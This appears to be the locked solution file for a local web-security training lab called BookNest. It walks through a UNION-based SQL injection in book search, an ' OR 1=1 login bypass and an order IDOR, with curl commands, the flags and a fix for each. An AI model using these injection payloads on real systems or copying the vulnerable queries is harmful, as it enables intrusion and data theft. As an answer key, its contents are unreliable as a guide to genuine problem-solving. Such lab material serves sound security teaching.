# BookNest — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution booknest`.

Start with `bountylab start booknest` and open `http://127.0.0.1:18084`.
Test accounts: `alice@test.local / Alice#2026`, `bob@test.local / Bob#2026`.

---

## 1. `search-union-sqli` (critical, CWE-89, 400 points)

**Root cause:** `GET /api/books?q=` is interpolated into the query:

```js
`SELECT id, title, author, price FROM books WHERE title ILIKE '%${q}%' OR author ILIKE '%${q}%'`
```

The query returns **4 columns** (id, title, author, price).

```powershell
curl.exe -s "http://127.0.0.1:18084/api/books?q=%27%20UNION%20SELECT%20100,name,value,0%20FROM%20secrets%20--%20"
```

(URL-encoded: `' UNION SELECT 100,name,value,0 FROM secrets -- `.)

The `warehouse-api-key` secret contains:

```
FLAG{sq1_uni0n_s34rch_3xtr4ct5_s3cr3ts}
```

**Fix:** parameterized queries (`WHERE title ILIKE $1` with `%${q}%` as the value),
and never return raw database errors.

---

## 2. `login-sqli-bypass` (critical, CWE-89, 500 points)

**Root cause:** the login concatenates both fields:

```js
`SELECT id, email, role, name FROM users WHERE email = '${email}' AND password = '${password}'`
```

Send `email` = `' OR 1=1 -- ` (with a trailing space) and any password.
The first row is the admin, so the session becomes the admin.

```powershell
'{"email":"'"'"' OR 1=1 -- ","password":"x"}' | Set-Content -Encoding ascii login.json
curl.exe -s -c cookies.txt -X POST http://127.0.0.1:18084/api/login -H "Content-Type: application/json" --data-binary "@login.json"
curl.exe -s -b cookies.txt http://127.0.0.1:18084/api/admin/panel
```

```
FLAG{l0g1n_byp4ss_w1th0ut_p4ssw0rd}
```

**Fix:** parameterized queries + hashed passwords (scrypt/argon2), and never
reveal whether the email or the password was wrong.

---

## 3. `order-idor` (high, CWE-639, 300 points)

**Root cause:** `/api/orders/:id` fetches by id only.

```powershell
# after signing in as alice (see above, or the real account)
curl.exe -s -b cookies.txt http://127.0.0.1:18084/api/orders/2
```

Bob's order note contains:

```
FLAG{0rd3rs_1d0r_4g41n_n0t_y0urs}
```

**Fix:** `WHERE id = $1 AND user_id = $2`, answer 404 on mismatch.
